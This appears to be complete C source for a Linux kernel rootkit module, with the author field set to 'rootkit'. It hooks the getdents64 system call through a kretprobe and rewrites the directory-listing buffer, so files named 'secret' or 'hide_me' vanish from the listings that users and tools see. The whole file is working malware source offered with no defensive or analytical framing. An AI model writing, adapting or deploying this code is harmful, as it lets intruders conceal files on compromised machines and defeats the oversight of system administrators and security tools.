/*
 * file_hide - 通过 kretprobe hook getdents64 过滤目录项，实现隐藏指定文件/目录
 *
 * 原理：在 __x64_sys_getdents64 返回后，从用户态 buffer 中移除匹配 hidden_names 的项，
 *       再写回用户态并修改返回值（字节数）。
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/ptrace.h>
#include <linux/uaccess.h>
#include <linux/fs.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("rootkit");
MODULE_DESCRIPTION("Hide specified files from getdents64");

/* 与内核/用户态 getdents64 使用的布局一致 */
struct linux_dirent64 {
	u64		d_ino;
	s64		d_off;
	unsigned short	d_reclen;
	unsigned char	d_type;
	char		d_name[];
};

/* ---------- 要隐藏的名字（可后续改为 procfs 等动态配置）---------- */
static const char *hidden_names[] = {
	"secret",
	"hide_me",
	NULL
};

#define GETDENTS_BUF_SIZE	4096
#define MAX_ENTRY_CTX		16

/* 用于在 kretprobe entry/return 之间传递参数 */
struct getdents_ctx {
	unsigned long	user_buf;
	unsigned long	count;
	bool		used;
};
static DEFINE_SPINLOCK(ctx_lock);
static struct getdents_ctx ctx_pool[MAX_ENTRY_CTX];

/* 每个 CPU 一块 buffer，避免在 kretprobe 里动态分配 */
static DEFINE_PER_CPU(char[GETDENTS_BUF_SIZE], file_hide_buf);
/* 当前 CPU 上本次 getdents64 对应的 ctx 下标（entry 写，return 读，避免用 ri->data）*/
static DEFINE_PER_CPU(int, getdents_ctx_index) = -1;

static struct kretprobe kp_getdents64;

/* 名字是否在隐藏列表中（精确匹配） */
static bool name_should_hide(const char *name)
{
	int i;

	if (!name || name[0] == '\0')
		return false;
	for (i = 0; hidden_names[i] != NULL; i++) {
		if (strcmp(name, hidden_names[i]) == 0)
        {
            printk(KERN_ALERT "hidden_names[%d] = %s\n", i, hidden_names[i]);
            return true;
        }
			
	}
	return false;
}

/*
 * 在 buf[0..len) 中过滤掉应隐藏的目录项，紧凑到 buf 前部，返回新的字节数。
 * 不分配新内存，原地紧凑。
 */
static long filter_dirents(char *buf, long len)
{
	long pos = 0;   /* 读指针 */
	long out = 0;  /* 写指针 */

	while (pos < len) {
		struct linux_dirent64 *d = (struct linux_dirent64 *)(buf + pos);
		unsigned short reclen = d->d_reclen;

		if (reclen == 0)
			break;
		if (pos + reclen > len)
			break;

		if (name_should_hide(d->d_name)) {
			/* 跳过此项，不拷贝 */
			pos += reclen;
			continue;
		}
		/* 保留此项：拷贝到 out 位置 */
		if (out != pos)
			memmove(buf + out, buf + pos, reclen);
		out += reclen;
		pos += reclen;
	}
	return out;
}

/* kretprobe entry：保存用户 buffer 指针和 count 到 per-CPU 可见的 ctx 槽 */
static int handler_getdents64_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct pt_regs *syscall_regs;
	unsigned long dirp, count;
	int i;

	(void)ri;
	syscall_regs = (struct pt_regs *)regs->di;
	dirp = syscall_regs->si;
	count = syscall_regs->dx;

	*this_cpu_ptr(&getdents_ctx_index) = -1;
	spin_lock(&ctx_lock);
	for (i = 0; i < MAX_ENTRY_CTX; i++) {
		if (!ctx_pool[i].used) {
			ctx_pool[i].user_buf = dirp;
			ctx_pool[i].count    = count;
			ctx_pool[i].used     = true;
			*this_cpu_ptr(&getdents_ctx_index) = i;
			spin_unlock(&ctx_lock);
			return 0;
		}
	}
	spin_unlock(&ctx_lock);
	return 0;
}

/* kretprobe return：根据保存的 buffer 拷贝并过滤，写回用户态并改返回值 */
static int handler_getdents64_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	int ctx_index = *this_cpu_ptr(&getdents_ctx_index);
	struct getdents_ctx *ctx;
	long orig_ret = regs->ax;  /* 原 syscall 返回的字节数 */
	char *buf;
	long new_ret;

	(void)ri;
	if (ctx_index < 0 || ctx_index >= MAX_ENTRY_CTX)
		goto out;
	ctx = &ctx_pool[ctx_index];
	if (!ctx->used || orig_ret <= 0)
		goto out;

	buf = (char *)this_cpu_ptr(&file_hide_buf);
	if (orig_ret > GETDENTS_BUF_SIZE)
		goto out;

	if (copy_from_user(buf, (void __user *)ctx->user_buf, orig_ret))
		goto out;

	new_ret = filter_dirents(buf, orig_ret);
	if (new_ret < orig_ret) {
		if (copy_to_user((void __user *)ctx->user_buf, buf, new_ret))
			goto out;
		regs->ax = new_ret;  /* 修改返回给用户态的字节数 */
	}

out:
	if (ctx_index >= 0 && ctx_index < MAX_ENTRY_CTX) {
		spin_lock(&ctx_lock);
		ctx_pool[ctx_index].used = false;
		spin_unlock(&ctx_lock);
		*this_cpu_ptr(&getdents_ctx_index) = -1;
	}
	return 0;
}

static int __init file_hide_init(void)
{
	int ret;

	kp_getdents64.entry_handler = handler_getdents64_entry;
	kp_getdents64.handler       = handler_getdents64_return;
	kp_getdents64.kp.symbol_name = "__x64_sys_getdents64";

	ret = register_kretprobe(&kp_getdents64);
	if (ret < 0) {
		pr_err("file_hide: register_kretprobe failed: %d\n", ret);
		return ret;
	}
	pr_info("file_hide: hooked getdents64, hiding: secret, hide_me\n");
	return 0;
}

static void __exit file_hide_exit(void)
{
	unregister_kretprobe(&kp_getdents64);
	pr_info("file_hide: unloaded\n");
}

module_init(file_hide_init);
module_exit(file_hide_exit);
